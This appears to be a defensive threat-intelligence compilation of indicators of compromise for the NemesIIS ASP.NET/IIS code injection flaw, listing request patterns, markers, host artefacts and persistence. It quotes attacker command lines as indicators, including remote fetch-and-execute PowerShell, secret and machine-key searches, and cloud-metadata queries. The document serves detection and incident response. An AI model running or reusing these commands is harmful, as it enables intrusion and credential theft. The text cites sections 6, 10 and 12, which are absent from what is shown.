# NemesIIS (CVE-2026-142748): Published Indicators of Compromise

| | |
|---|---|
| Author | Christoph Gruber |
| First published | 10 December 2026 |
| Last updated | 15 December 2026, 05:43 UTC |
| Status | Living document, consolidated from public vendor reporting and reviewed hourly by an automated task; see the change log in section 12 |
| Classification | TLP:CLEAR (all content derived from public sources) |
| Licence | Apache License 2.0 |

## 1. Summary

Traceable indicators of compromise for NemesIIS exist and have been published independently by several vendors since 9 December 2026. The vulnerability is a pre-authentication code injection flaw in ASP.NET on .NET Framework, reachable through IIS with a single HTTP request (CVSS 3.1: 9.8, CWE-94).

The published indicators fall into three reliability classes:

1. **Request patterns and host artefacts** are stable across campaigns and are the best basis for hunting.
2. **File hashes** identify specific payloads of individual actors and are reliable for those payloads only.
3. **IP addresses, ports and domains** rotate quickly. Huntress deliberately omitted IP addresses for that reason, and Bitdefender advises searching a whole /24 range rather than single addresses.

All network indicators in this document are defanged. Source keys in square brackets refer to section 10.

## 2. Timeline

| Date (2026) | Event | Source |
|---|---|---|
| 2 December | Flaw reported to Microsoft by Searchlight Cyber | [H] |
| 8 December | Microsoft ships fixes; VulnCheck publishes a root-cause analysis with a basic proof of concept | [H] |
| 8 December, 21:09 UTC | First public proof-of-concept repositories appear on GitHub | [TD] |
| 8 December, 23:22 UTC | First exploitation attempts, initially from commercial attack surface scanners | [AW] |
| 9 December, about 07:00 UTC | Broad exploitation begins after a working exploit request becomes public | [AW] |
| 9 December, 07:20 UTC | First code-injection attempt in Arctic Wolf telemetry; 34,794 HTTP events across 124 payload families by the time of its publication | [AW] |
| 9 December, 08:44 and 08:51 UTC | Bitdefender sees exploitation across many devices from 08:44; Sophos sees `w3wp.exe` starting `cmd.exe` for reconnaissance from 08:51, later on more than 181 hosts in 149 organisations | [BD], [SO] |
| 9 December | Searchlight Cyber publishes its full write-up | [H] |
| 9 December | CISA adds the CVE to the Known Exploited Vulnerabilities catalogue, due date 12 December; UK NCSC confirms active exploitation | [Q] |
| 9 December, 16:37 UTC | Huntress counts more than 532 affected servers in about 465 organisations | [H] |
| 9 December, 17:16 to 19:15 UTC | Campaign against RD gateways and RD Web Access servers affects 29 hosts | [H] |
| 9 December, 21:00 UTC | Huntress counts more than 1,579 affected servers in about 1,437 organisations | [H] |
| 10 December, 02:30 UTC | Huntress counts 2,261 affected hosts | [H] |
| 10 December, 14:34 UTC | Huntress counts about 3,004 affected servers in about 2,724 organisations and reports keyed web shells and fileless loaders | [H] |
| 10 December, 17:00 UTC | Huntress counts about 3,157 affected servers in about 2,863 organisations, including a wave of about 100 newly compromised hosts between 15:40 and 15:50 UTC | [H] |
| 10 December, 21:16 UTC | Huntress counts about 3,247 affected servers in about 2,945 organisations | [H] |
| 11 December, 22:31 UTC | Huntress counts at least 3,374 affected servers in about 3,051 organisations; new compromises peaked at about 145 servers per hour on the evening of 9 December and had fallen to about three per hour by the afternoon of 11 December; re-exploitation of unpatched or uncleaned servers, including Server 2012 R2, is observed | [H] |
| 10 December, scan data | ThreatDefence reports more than 2,300 source addresses and more than 625,000 exploit attempts in the first 30 hours, and more than 530,000 ASP.NET services still on an unpatched build | [TD] |
| 9 to 10 December, honeypot data | Previdian records 10,839 exploitation attempts from 738 source addresses; these do not establish successful execution | [P] |
| 10 to 11 December | Microsoft lists the flaw as exploited; CISA marks it as used in ransomware campaigns | [TD] |
| 9 December, from 14:58 UTC | Sophos telemetry records Weaxor ransomware samples on 22 servers in 21 organisations; the samples predate disclosure, so Sophos assumes NemesIIS was added as an initial access vector to existing Weaxor operations | [SO] |
| 9 December, 09:22 UTC | Acronis corrects its first observation of malicious activity to a server in Europe, followed within the hour by Asia-Pacific and the Americas; on 11 December attackers still ran commands on servers that were unpatched or not restarted | [AC] |
| 12 December, 13:33 UTC | Huntress counts at least 3,395 affected servers in about 3,066 organisations and reports ransomware deployed shortly after exploitation in a few incidents, all on Windows Server 2012 R2 hosts that had been isolated and later returned to service | [H] |
| 13 December | Sophos MDR documents two ransomware incidents consistent with NemesIIS exploitation, using different encryptors, loaders and infrastructure | [SO] |
| 11 to 14 December | Field Effect sees commands passed in the `X-C` request header, which IIS does not log by default, renamed output files and completion markers, and from 13 December short request bursts against `/owa/` only | [FE] |

## 3. How to Read the Indicators

A single indicator rarely proves compromise. TrustedSec separates three evidence levels, which should be kept apart in any incident record [TS]:

| Level | Evidence | Meaning |
|---|---|---|
| Attempt | Suspicious request in IIS, HTTPERR, proxy or WAF logs | The server was targeted |
| Compilation | `w3wp.exe` launching `vbc.exe`, new generated source under Temporary ASP.NET Files | The request reached the compiler |
| Execution | Unexpected commands, verified output, correlated file or network activity | Attacker code ran |

Two further points matter for triage:

- Markers such as `NEMESIIS-RCE:` or `X-Marker: hackedhacked` originate partly from public proof-of-concept code and scanners. They show that execution was tested, not who tested it.
- An in-process variant runs managed code inside `w3wp.exe` without spawning a shell. A missing `cmd.exe` child or a clean web root does not close an investigation [TS].

## 4. Request Indicators (IIS, HTTPERR, Reverse Proxy, WAF)

IIS logs spaces as `+`. Preserve the raw request next to any decoded form, and include HTTP.sys HTTPERR logs, because requests rejected before the application may appear only there [TS].

| Indicator | Context | Source |
|---|---|---|
| Path begins with `/:",1)` using U+201D as the quotation mark; regex `^/:",1\)` | Start of every exploit request Huntress analysed | [H] |
| `Shared[+\s]Sub[+\s]New.*HttpContext\.Current\.Response` | Injected Visual Basic initialiser visible in the logged path | [H], [BP] |
| `Sub[+\s]R\(__ctrl\)[+\s]#Const[+\s]P=1[+\s]#EndIf` | Tail of the payload wrapper | [H] |
| `(/\.\.\.){7,8}/Windows/WinSxS/[^/]*aspnet_webadmin_b03f5f7f11d50a3a[^/]*/default\.aspx` | Dot-segment traversal to the WebAdmin carrier page | [H] |
| `%E2%80%9C`, `%E2%80%9D`, `%EF%BC%82` together with `%E2%80%A8` or `%E2%80%A9` | Encoded Unicode quotes combined with line separators | [TS], [BD] |
| `/(X(A))/` cookieless token followed by a query after a `..` segment | Supporting signal only; a cookieless token alone is not malicious | [TS], [BD] |
| Mapped physical path longer than about 259 characters, with runs of three or more dots | Length padding around the traversal | [TS], [BD] |
| `#ExternalSource`, `#If`, `#Const` in the URL | Compiler directives; keywords alone are not sufficient | [TS] |
| `WScript.Shell`, `StdOut.ReadAll` in the URL | Command execution and output capture inside the request | [BP] |
| GET for `o_[a-z0-9]{6}\.txt` | Attacker reading back command output; implies a command ran | [H] |
| Probe paths `nemesiis-probe.aspx`, `NonexistantProbe.aspx.js`, `Probe.ashx`, `iisstart.htm.js` | Exploit probes, not necessarily files on disk | [AW] |
| Requests without a User-Agent header; padding-only paths of 250 to 298 characters | Scanner and exploit request traits | [H] |
| `s_autogenKeys`, `ValidationKey` or `system.web/machineKey` in the requested path | In-process machine key extraction by reflection; leaves no child process | [AW] |
| `(S(` cookieless token at the start of the path; `..?` followed by backslash traversal, logged in the URI stem | Supporting request traits | [AW] |
| Requests probing `.env`, `.git` and configuration files | Reconnaissance before a web shell is used | [SYM] |
| POST requests answered with HTTP 404 by recently created `.ashx` or other handlers | Possible keyed web shell use; the `default_jsbg.ashx` shell answers every request with a fake IIS 404 page | [FE] |
| Request for a random `.aspx` name, then the same name without extension followed by a colon, then the name without extension | Pre-exploitation check sequence that may precede exploitation | [FE] |
| Short bursts of requests against `/owa/` only, spread over six to eight addresses of one /24 within about 15 seconds; probes of WSUS ports 8530 and 8531 | Behaviour of the nemesiis-go tool since 13 December; source ranges in section 6.1 | [FE] |

### Headers, markers and user agents

| Indicator | Context | Source |
|---|---|---|
| `X-Marker: hackedhacked` | Validation header from the public demonstration | [AW], [TS], [BP] |
| `X-NemesIIS` / `X-Nemesiis`, `X-VulTriggered` | Validation headers | [AW], [TS] |
| `X-Cmd`, `X-C`, `X-NT` | Command or file-path input | [AW], [TS], [FE] |
| `X-P`, `X-Rid`, `X-Proof`, `X-Whoami`, `X-Out` | Request and output markers | [AW] |
| `NEMESIIS-RCE:`, `NEMESIIS-END` | Output markers in the response body or command line | [AW], [TS], [FE], [SYM] |
| `NEMESIIS-CMD-BEGIN`, `NEMESIIS-CMD-END`, `__NEMESIIS_DONE__` | Output markers | [FE], [BD], [SO] |
| `NEMESIIS` + identifier + two-digit index, for example `NEMESIIShosak00` to `03` or `NEMESIISr1vuo00` | Delimiters in the machine key collection command | [BP], [AW], [FE], [SO] |
| `NEMESIISvbs` | Output marker of a web shell variant, seen alongside `NEMESIIS-END` | [SYM] |
| `NEMESIISEND9F3A`, `nemesiis-end` appended to downloaded output; `NEMESIIStzfn900` to `03` | Further output markers in download and enumeration commands | [SO], [R7] |
| `ENDNMSS`; `NMT` plus digits and hyphens | Output delimiters of variant F | [FE] |
| User agents `nemesiis-cve-2026-142748-poc`, `Nemesiis-Auditor/1.0`, `Mozilla/5.0 (NemesIIS)` | Tooling fingerprints; trivially spoofable | [P], [TS], [FE] |
| User agent `Mozilla/5.0 (compatible; exposure-check)` with requests for `WebResource.axd`, `trace.axd` | Reconnaissance scanner, no injection | [TS] |
| Request header `X-Correlation-ID` on POST requests; response header `X-Cache` with `MISS`, `BYPASS` or `HIT` on a fake IIS 404 page | Key check and decoy behaviour of the `default_jsbg.ashx` web shell | [FE] |
| Section labels `~~D~~`, `~~DNS~~`, `~~W~~`, `~~DA~~`, `~~U~~`, `~~C~~`, `~~END~~`; also `@@` markers ending in `:B@@` or `:E@@` | Output labels in command lines of the Active Directory discovery variant; not seen in normal administration | [FE] |
| `NEMESIIS_OK`, `RDP_READY`, `RDP_FAIL`, `MARKEROK`, `HG<8 hex characters>` | Output and command markers around the `svc32` RDP backdoor installation and egress checks; hunting indicators only | [BD] |
| `X-Op`, `X-Exe`, `X-Args` together with `X-Cmd` | Command input headers of a fileless .NET loader running inside `w3wp.exe`, reported by other researchers; leaves no payload file and is removed by recycling the pool | [FE] |
| `X-Marker` response header prefixed `PWNED-` (whoami via WScript.Shell); `Nx-zD` marker with an `X-NxD` header; full-width Unicode for key characters | Further checker variants; full-width encoding can slip past ASCII-only WAF rules | [FE] |
| `KH-END` completion marker; `NEMESIIS-^CHK`; `NEMESIIS-DL:`, `NEMESIIS-RUN:OK` and `NemesIISEND-` prefixes | Renamed completion and wrapper markers in child command lines | [FE], [ACT], [ELH] |
| HTTP status 888 with `X-Marker: hackedhacked` in the response | Scanner check visible in IIS logs | [ACT] |
| User agent `Mozilla/5.0 (compatible; NemesIIS-Audit/1.0)`; `X-Marker` response value `LPGYVlacnaZM` | Further tooling fingerprint and fixed checker marker | [FEC] |

## 5. Host Indicators

### 5.1 Process behaviour

| Indicator | Context | Source |
|---|---|---|
| `w3wp.exe` starting `cmd.exe`, `powershell.exe`, `whoami.exe`, `hostname.exe`, `nslookup.exe`, `sqlps.exe` or `certutil.exe` | Core post-exploitation pattern, running under an application pool identity (SID prefix `S-1-5-82-`) | [FE], [BD], [TS] |
| `w3wp.exe` to `vbc.exe` (with `cvtres.exe`; Huntress saw `vbc.exe` start in pairs), `App_Web_*.vb` created by `w3wp.exe` | Compilation stage; correlate with requests and commands, and do not require exactly two compiler starts | [AW], [BD], [TS], [H] |
| `"C:\Windows\System32\cmd.exe" /c <command> > C:\Windows\TEMP\o_<6 chars>.txt 2>&1` | Loader command line under `w3wp.exe` | [H] |
| `whoami&echo RCE:&set /a <8 digits>-1` | Execution test, variant A | [FE], [H], [R7] |
| `echo HG<8 hex>` followed by `&& whoami` | Execution test, variant B | [FE], [BD] |
| `powershell -NoP -NonI -Exec Bypass -EncodedCommand` under `w3wp.exe` | Writable-directory probe, variant C | [FE] |
| `iex(irm('http:{0}{0} ... '-f[char]47))` | Remote script execution, variant D | [FE], [SYM] |
| `-NoProf -NonInterac -OutPutFormat Text -Encod`, Base64 prefix `PAAjACAAVgBhAGwAaQBkAGEAdABlACAAYwBsAHUAcwB0AGUAcgAg` | Mass-campaign stager leading to Cobalt Strike | [BD] |
| `findstr /si /i /m "connectionString AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY machineKey EncryptionKey DecryptionKey DATABASE_URL" C:\inetpub\wwwroot\*` | Secret search | [H], [FE] |
| `findstr` for `machineKey` in the .NET Framework Config directories, `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys`, `whoami /user` | Machine key collection | [BP], [FE], [R7] |
| `type` of `applicationHost.config`, `administration.config`, `redirection.config` or `metabase.xml` under `w3wp.exe` | Configuration harvest | [FE] |
| `curl.exe` to `169.254.169.254` or `metadata.google.internal` under `w3wp.exe` | Cloud metadata query | [FE] |
| `certutil.exe` with `-decode` or `-urlcache` under `w3wp.exe`; repeated `echo` piped to `set /p=` with long Base64 strings | Web shell upload in pieces | [FE] |
| `netsh wlan show profiles` under `w3wp.exe` | Wi-Fi profile enumeration | [FE] |
| `werfault.exe` with outbound web connections and no crash; `svchost.exe -k wksvc` with an unexpected parent | Cobalt Strike beacon injection targets | [BD], [R7] |
| Defender exclusion for `C:\ProgramData\netsvc`; commands stopping competing miners and restarting `netsvc.exe` | Miner installation under `w3wp.exe` | [H], [SYM] |
| Named pipe ending in `\pipe\spoolss` with a 32-hex-character prefix | Print spooler escalation to SYSTEM | [BD] |
| `cmd /c (<command>) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END:<random>>>%TEMP%\o` | Web shell command wrapper under `w3wp.exe`, NemesIIS-End campaign | [SYM] |
| `cmd /c echo NEMESIIS-RCE:<identifier> & whoami`; `echo NMT` plus digits and hyphens, then `& whoami & hostname & ver` | Execution check and reconnaissance under `w3wp.exe`, variant F | [FE], [H] |
| `wmiprvse.exe` starting `pythonw.exe` from `C:\ProgramData\Microsoft\Windows\Caches\9f2c7a1e4b6d48c0a3e5f7b9d1c3e5a7\` | Execution of the `c2py` Python implant | [SYM] |
| Single discovery commands under `w3wp.exe` (`ping` to a public resolver, `tasklist /svc`, `ipconfig /all`, `arp -a`, `net view /domain`, listing of `C:\Users\Public`), each writing to `C:\Windows\Temp\o_<6 chars>.txt` | Discovery before `AGHelper_x64.exe` was started | [FE] |
| Encoded PowerShell under `cmd.exe` and `w3wp.exe` waiting for numbered `.b64` fragments, joining and decoding them into an executable in the temp directory and starting it | Final step of the upload in pieces | [FE], [SYM] |
| `reg add HKCU\Software\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell /v ExecutionPolicy /d Bypass /f`, then `powershell -NoProfile -WindowStyle Hidden -File C:\Windows\Temp\b.ps1 -Detachneng`; fallback from `C:\Users\Public\b.tmp` with a `-Detach` switch | Execution policy change and hidden start of the `x.ps1` stager | [SYM] |
| `c2py_install\phantom.ps1` running `install_en.ps1 -SkipDownload -SevenZip 7z.exe` | Installer of the `c2py` Python implant | [SYM] |
| `cmd /c set /a <number>+<number> > C:\Windows\Temp\o_<random>.txt`, followed by `dir C:\inetpub\wwwroot` and a `reg query` of the AutoGenKeys key with `/s` | Execution check and machine key collection before a stager download from 149.104.111[.]71 | [SYM] |
| PowerShell output with verification markers prefixed `ARTEX-AVK-` | Deployment script of the suspected AV killer and FleetAgent V8; Blackpoint sees a preliminary link to ARTEX tooling | [BP] |
| Output labelled `ARTEX-P5-`; command lines containing `MARKEROK` after a connectivity check; `echo M` plus ten digits and `k` | Further markers of the mass campaign and its stagers | [BD] |
| `findstr /i "physicalPath"` against `applicationHost.config`, output appended to `%TEMP%\o` and closed with `ENDNMSS` | Web root discovery before a web shell write | [FE] |
| `echo NMS-<12 hex characters>,<host name>,<host name>$,AMD64` followed by `whoami`, `hostname`, `ipconfig`, `systeminfo`; `tasklist` output written to `.nms_<random>.out` and deleted about 8 seconds later | Recon batch marker and clean-up | [SYM] |
| `appcmd.exe list config` for the `machineKey` section, `aspnet_regiis.exe -pd system.web/machineKey`, `reg query` of `AutoGenKeyV4` under `w3wp.exe` | Machine key discovery commands covered by the Huntress Sigma rules; not each stated as observed | [H] |
| `mshta.exe` fetching a remote HTA file in the worker process tree | Step ahead of a security tool killer | [BD] |
| Dump of environment variables matching `OPENAI`, `ANTHROPIC`, `AZURE_OPENAI`, `API_KEY`, `SECRET`, `TOKEN`; compressed and Base64-encoded `appsettings` files and `DefaultAppPool.config`; sweeps of `C:\inetpub`, `C:\websites`, `C:\ProgramData` and Plesk and MailEnable configuration | Secret theft scripts | [BD] |
| `powershell -nop -c (pwd).Path` under `w3wp.exe` | Working-directory check among the execution test variants | [FE] |
| `powershell.exe -NoProfile -NonInteractive -Command [IO.File]::WriteAllBytes(...)` with `[Convert]::FromBase64String`, target under `C:\inetpub\wwwroot` | Web shell write in a single command, seen with `default_jsbg.ashx` | [FE] |
| `cmd.exe /c start /b powershell -c "iWR -USEb hxxp://3024601841:1999/c\|ieX"` | Detached script download with abbreviated aliases; `3024601841` is the decimal form of 180.71.194[.]241, so also search command lines for decimal, hex and octal IP forms | [FE] |
| `WmiPrvSE.exe` starting `notepad++.exe` from `C:\ProgramData` or `C:\Windows\Temp` | Backdoor sideloaded into a signed portable Notepad++ and launched through WMI, outside the `w3wp.exe` tree; reported by other researchers | [FE] |
| Single `cmd.exe` command under `w3wp.exe` running `hostname`, reading `%USERDOMAIN%` and `%USERDNSDOMAIN%`, `whoami`, `whoami /groups` filtered for Domain Admins with `findstr`, `net user /domain` and `net group "Domain Computers" /domain`; output to `%TEMP%\o`, errors to `%TEMP%\e`, closed with `NEMESIIS-END` | Automated Active Directory discovery that checks whether the pool identity is a domain admin; may precede lateral movement | [FE] |
| `nltest /dclist`, `nltest /trusted_domains`, `net group` queries for Domain Admins, Domain Controllers and Domain Computers; `net.exe` or `net1.exe` with `/domain` under `w3wp.exe` | Active Directory enumeration by a NemesIIS operator, reported by other researchers; typically precedes lateral movement | [FE] |
| `cmd.exe` under `w3wp.exe` with arguments taken from the `X-C` request header, stdout to `%TEMP%\kh_of<id>`, stderr to `%TEMP%\kh_ef<id>`, then `KH-END` appended | Header-driven command execution; the command is absent from default IIS logs; the matching request returned HTTP 500 after about 20 seconds | [FE] |
| `w3wp.exe` starting `cmd.exe` and PowerShell that download and run `install.ps1` from 156.246.93[.]111 (port 8081, later 80), bypassing the proxy and disabling certificate validation | New loader activity; a second PowerShell process then made repeated outbound connections | [FE] |
| Scheduled tasks running `MSBuild.exe /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_<ID>\project.xml"` as SYSTEM, followed by `csc.exe` reading a command file from a random folder under `C:\Windows\TEMP`, `cvtres.exe` and `schtasks.exe /Delete` | Inline MSBuild task compiling C# at run time ahead of ransomware on Server 2012 R2 | [H] |
| `net.exe stop MSSQLSERVER`; `wmic.exe service where "name like 'mssql%'" call stopservice`, and the same for `mysql%` | Database service shutdown before encryption | [H] |
| `DllHost.exe` with the CMSTPLUA GUID `{3E5FC7F9-9A51-4367-9063-A120244FBEC7}`; `rundll32` loading the `DWriteCreateFactory` export | UAC bypass and loader steps of the EDR-killer chain behind `avkiller_2d.zip` (Acronis cluster WinWatchdog) | [ACT] |
| `rundll32 C:\Windows\Temp\ps_7194d050.dat,PsRun` | Loader of the `nms` cloud-credential and machine-key collector before contact with 172.245.80[.]44 | [ACT] |
| `vbc.exe` or `csc.exe` under `w3wp.exe` with a `Temporary ASP.NET Files\...\*.cmdline` argument, followed about a second later by `cmd.exe` or `powershell.exe` | Most reliable endpoint sequence for command execution, independent of marker strings | [ACT] |
| PowerShell under the IIS worker reading `ValidationKeyInternal` or `DecryptionKeyInternal` | Machine key extraction by reflection | [ELH], [FEC] |
| `nltest /domain_trusts`; Defender exclusion for `C:\Windows\System32\comsvcs.dll`; `agent.exe` creating a SYSTEM scheduled task and starting a network-execution utility with an NTLM hash and the `atexec` method | Domain trust discovery and lateral movement preparation on single hosts | [ELH] |

### 5.2 Files and paths

| Indicator | Context | Source |
|---|---|---|
| `C:\Windows\TEMP\o_[a-z0-9]{6}.txt` | Command output file | [H], [AW], [BP], [BD], [R7], [SO] |
| Files named `o` and `e` in the application pool identity's temp directory | Captured stdout and stderr; weak on its own | [FE], [TS] |
| `C:\Windows\Temp\KB<digits>.tmp` | Output of `whoami` | [H] |
| `nmx_<8 hex>.txt`, `o.txt`, `n1407d89c.txt`, files starting with `hdbnljaf` in `C:\Windows\Temp` | Output files | [FE], [AW], [SO] |
| `nem_<8 hex>.txt` | Output file pattern alongside `nmx_<8 hex>.txt` | [SO] |
| `zz_probe.txt`, written and deleted under `C:\inetpub\wwwroot` or, on Windows Server Essentials, `C:\Program Files\Windows Server\Bin\WebApps\Site` | Writable-directory probe | [FE], [SYM] |
| `C:\inetpub\wwwroot\ant.aspx` | AntSword-compatible web shell | [AW] |
| `C:\inetpub\wwwroot\w<8 hex>.aspx`, `resp1a2b3.aspx`, `nms_k7p.aspx` | Web shell write targets | [FE], [AW] |
| `s.b64` in the temp directory | Web shell staging before `certutil -decode` | [FE] |
| `C:\Windows\Temp\svchost.exe` (run with `--bypass`), `%TEMP%\mjPPoTab\svchost.exe`, `%TEMP%\wiLpaAn7\svchost.exe` | Masqueraded second stage (TDGate, mining relay) | [H], [AW], [FE], [SYM], [DD] |
| `C:\Windows\Temp\.X83d322-u` | Artefact after `svchost.exe` execution | [AW] |
| `nm-helper.exe` | XMRig-associated miner | [H] |
| `C:\Windows\Temp\gp.exe` (`GodPotato-NET4.exe`) | Privilege escalation tool | [H] |
| `C:\ProgramData\pwsh.exe`, `C:\ProgramData\b.bat`, `C:\ProgramData\netsvc\config.json` | Atypical PowerShell binary, batch file and configuration | [AW] |
| `iis2.exe` / `FinalNimAgent.exe` | Renamed Nim-based agent | [AW], [FE], [SO] |
| `C:\Windows\Temp\svc.exe`, `C:\Windows\Temp\p.ps1`, `install.ps1`, `C:\Users\Public\AGHelper_x64.exe` | Further payloads and loaders | [FE], [H] |
| `C:\ProgramData\winsvc.exe`, `%APPDATA%\Microsoft\EdgeUpdate\winsvc.exe`, `v8agent.exe` | FleetAgent V8 deployment | [FE], [BP] |
| `C:\ProgramData\WinHost\winhost.exe` | Executable saved by a stager under `w3wp.exe` | [BD] |
| `zoom.exe` with `WINMM.dll` in a `W<random number>` folder under the temp directory; `config_oegzvp.tmp` | DLL sideloading chain | [FE], [BP] |
| `svchost.` + 5 random characters in `C:\Windows\System32` | Mallox ransomware executable | [BD] |
| `C:\inetpub\wwwroot\r399db.txt` | Staged SQL and application discovery output | [AW] |
| `m15.dll` | Small .NET DLL targeting RD gateways to steal the machine key | [H] |
| `C:\ProgramData\netsvc`, `netsvc.exe` | Monero miner location and binary | [H] |
| `%TEMP%\EdgeComponentStaging\` | Embedded Python 3.11.7 location; a randomly named script is run via `pythonw`; the backdoor reads its C2 address from an Ethereum smart contract (EtherHiding) | [H] |
| `%Startup%\MicrosoftEdgeUpdate.cmd`, `<8 hex>_svc.cmd` | Startup and service script artefacts | [H] |
| `_vti_<6 hex>.aspx` in `aspnet_client`, `system_web`, `Config` or `App_Start` | Keyed web shells used for persistence | [H] |
| `C:\Users\Public\nvm.exe`, `Travel.dll` | Dropper (downloaded disguised as band.png) and in-memory Cobalt Strike beacon DLL | [BD] |
| `p214e94.ps1` | PowerShell loader, NemesIIS-End campaign | [SYM] |
| `C:\ProgramData\Microsoft\Windows\Caches\9f2c7a1e4b6d48c0a3e5f7b9d1c3e5a7\`, `c2py_watch_4c8e5c05.ps1`, `run_support.ps1` | Staging directory and scripts of the `c2py` Python implant | [SYM] |
| `C:\Windows\Temp\b.dat` renamed to `C:\Windows\Temp\b.ps1` | PowerShell stager, downloaded as `x.ps1` | [SYM] |
| `C:\Users\Public\client.exe`, `C:\Users\Public\svchost.exe`, `C:\Users\Public\updater.exe` | Second-stage executables saved in the public user profile | [SYM] |
| `svchost.exe_<n>.b64`, `cve.exe_<n>.b64` (up to 100), `GodPotato.exe_<n>.b64` (up to 12) in the temp directory | Base64 fragments of payloads uploaded in pieces | [FE], [SYM], [BD] |
| `nm.t` in each directory under `C:\inetpub\wwwroot` | Web-root write probe written by a `for /d` loop | [SYM] |
| `install_status.txt`, `remote_install.log` | Written by `i.ps1`, which installs a persistent implant described as PowerShell Empire-derived and disables Windows Defender | [SYM] |
| ASPX web shell with a modification date about 18 years in the past | Timestomped web shell under a web root | [H] |
| `conhost.exe` decoded by `certutil` from a downloaded Base64 file, run, after which the encoded file is deleted | Payload variant from the same host as `FinalNimAgent.exe` | [SO] |
| `C:\inetpub\wwwroot\default_jsbg.ashx` | Keyed C# generic handler web shell; write attempted, creation not established | [FE] |
| Web shells with the custom extension `.q7x`, mapped as ASP.NET pages by a handler entry in `web.config` | Password-protected web shells that evade searches limited to `.aspx` | [FE] |
| Cygwin toolkit on a compromised server | Unix-like tooling deployed by an operator | [H], [FE] |
| `sh.aspx` | Web shell name from Microsoft guidance as relayed by Field Effect, alongside PrintSpoofer and GodPotato escalation attempts | [FE] |
| `Microsoft\EdgeUpdate\ewzio2zs\ths75esvc.exe` under `%APPDATA%` or `%LOCALAPPDATA%` | Intended persistent install path of FleetAgent V8 | [BP] |
| `%TEMP%\nwt.exe`, fallbacks `C:\Windows\Temp\nwt.exe`, `C:\ProgramData\nwt.exe`, `%PUBLIC%\nwt.exe`; `.X19841f-u` in `%TEMP%` | TdAgent saved by the stage 1 loader from `/nw2.exe`; loader may add Defender exclusions and fall back to `certutil -urlcache` or WMI | [AW] |
| `7d7f94ffc8.ps1`; files with extensions `.tmpab` and `.sorry` | Second-wave PowerShell payload and ransomware-modified files on one server | [AW] |
| `C:\Windows\Temp\v.exe`, `C:\Windows\Temp\nemesiis.exe`, `C:\Windows\Temp\msedge_http.dll`, `C:\Windows\Temp\ml.ps1` | Files saved by PowerShell under the IIS worker from the payload hosts in section 6.1; `ml.ps1` is run with `-ep bypass` | [BD] |
| `C:\Windows\Temp\Chrome-111.exe`, plus copies under random 10 to 13 character names in `C:\Windows\Temp` | Chrome-1 miner loader; it resolves a legitimate public Monero pool, so use that for hunting only | [BD] |
| `C:\ProgramData\DeviceHealth_<ID>\project.xml`, marker `C:\ProgramData\DeviceHealth_marker_<id>.txt`, `payload.dat`, `FileEncryptor20.dll`; development path `C:\test\` | Ransomware chain on Server 2012 R2 after exploitation | [H] |
| `C:\Windows\Temp\biont_status.log`, `C:\Windows\Temp\hwa_status.log`, `C:\Windows\Temp\tmpD353.tmp`; copies of `zoom.exe`, `WINMM.dll` and `config_oegzvp.tmp` under `%APPDATA%` | Second stage of the EDR-killer chain (Field Effect: variant E) | [FE], [ACT] |
| `nemesis_collect.ps1`; markers `nms-6f2a91c4`, `NEM_C2`, `nemesis_part_`; `C:\Windows\Temp\nms<digits>.txt`; web shells `_vti_<hex>.aspx` | Cloud-credential and machine-key collector (Acronis cluster `nms`) | [FE], [ACT] |
| `%TEMP%\hdbnljaf-<8 hex>`, `qufekocw-<8 hex>.<extension>`, `%TEMP%\hdbllhsmkmp-<8 hex>.zip`, `C:\Windows\Temp\p.ps1` | Working folder, received files and stolen-data archive of the information stealer delivered from the Filebin drop | [ACT] |
| `C:\ProgramData\b\wx.exe` (XMRig, rig ID `nz-%COMPUTERNAME%`), `C:\ProgramData\.k-<victim IP>_443` | Miner paths of the `wx` and `c05` mining clusters | [ACT] |
| `C:\ProgramData\windows-check-tools.exe` with `watchdog.vbs` and Run entry `GoogleUpdeter`; `--supervise` switch; `WinRing0x64.sys` loaded by XMRig; NSSM service name `Audisrvv` | Go backdoor copy, restarter and logon persistence; EtherHiding implant watchdog mode; vulnerable driver and miner service | [DD] |
| `C:\ProgramData\WinHost\` with `winhost.exe`, `agent.exe`, `whsvc.bat`, `whdl_curl.log`; web shells named `settings_prod_*.aspx` | WinHost mining staging directory filled by curl started through WMI; observed web shell name pattern | [ELH] |
| `C:\inetpub\wwwroot\lib_<random>.aspx`, `C:\Windows\TEMP\lib_<random>.b64` | Web shell and its Base64 staging file | [FEC] |
| `C:\Windows\Temp\cs_sync.exe`, `zcs.exe`, `recon2.bat` | Further payloads and a reconnaissance batch file | [FEC] |
| `RECOVERY INFORMATION.txt`; files with the extension `.rox` | Ransom note and encrypted-file extension | [FEC] |
| `C:\Windows\TEMP\EdgeComponentStaging\python-3.11.7-embed-amd64\pythonw.exe` | Embedded Python interpreter of the backdoor; watch for outbound connections | [NA] |

### 5.3 Persistence and accounts

| Indicator | Context | Source |
|---|---|---|
| Run key value `WinComponent` (HKCU and HKLM), `WinUpdateE7RH` | Registry persistence | [FE], [BP] |
| Scheduled tasks `WinComponent`, `WinUpdate`, `WinWatchdog` (observed with random suffixes, for example `WinUpdateZUJS3`, `WinComponentJVHZF`) | Task persistence | [FE], [BP] |
| `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WinComponent.lnk` | Startup persistence | [FE] |
| Local account matching `svc_iis*` (Bitdefender: `svc_iis` plus six hex characters), added to Administrators and Remote Desktop Users after GodPotato runs in memory | Reported backdoor account; hunting pattern | [AW], [BD], [AC], [ACT] |
| Mutex `Global\pdbehhhxzp` | FleetAgent V8 single-instance mutex | [BP] |
| Configuration switches `Switch.System.CodeDom.Compiler.DoNotSanitizeCodeDomPragmaFileName`, `Switch.System.Web.UseLegacySuspiciousPhysicalPathCheck`, `aspnet:UseLegacySuspiciousPhysicalPathCheck` | Compatibility overrides that re-open the flaw if enabled | [TS] |
| Scheduled task `MicrosoftEdgeUpdateTask<4 hex>` | Task persistence masquerading as the Edge updater | [H] |
| Scheduled tasks `c2pytmp` and `c2sys` | Tasks of the `c2py` Python implant; deleted by the operator at the end of that stage | [SYM] |
| Randomly named modules loaded into `w3wp.exe` that are not in the site configuration, with a hidden daily SYSTEM PowerShell task compiling code with `csc.exe` | Implant persistence | [BD] |
| Scheduled tasks `npp_<number>`, running as SYSTEM | Persistence of the Notepad++ sideloading backdoor | [FE] |
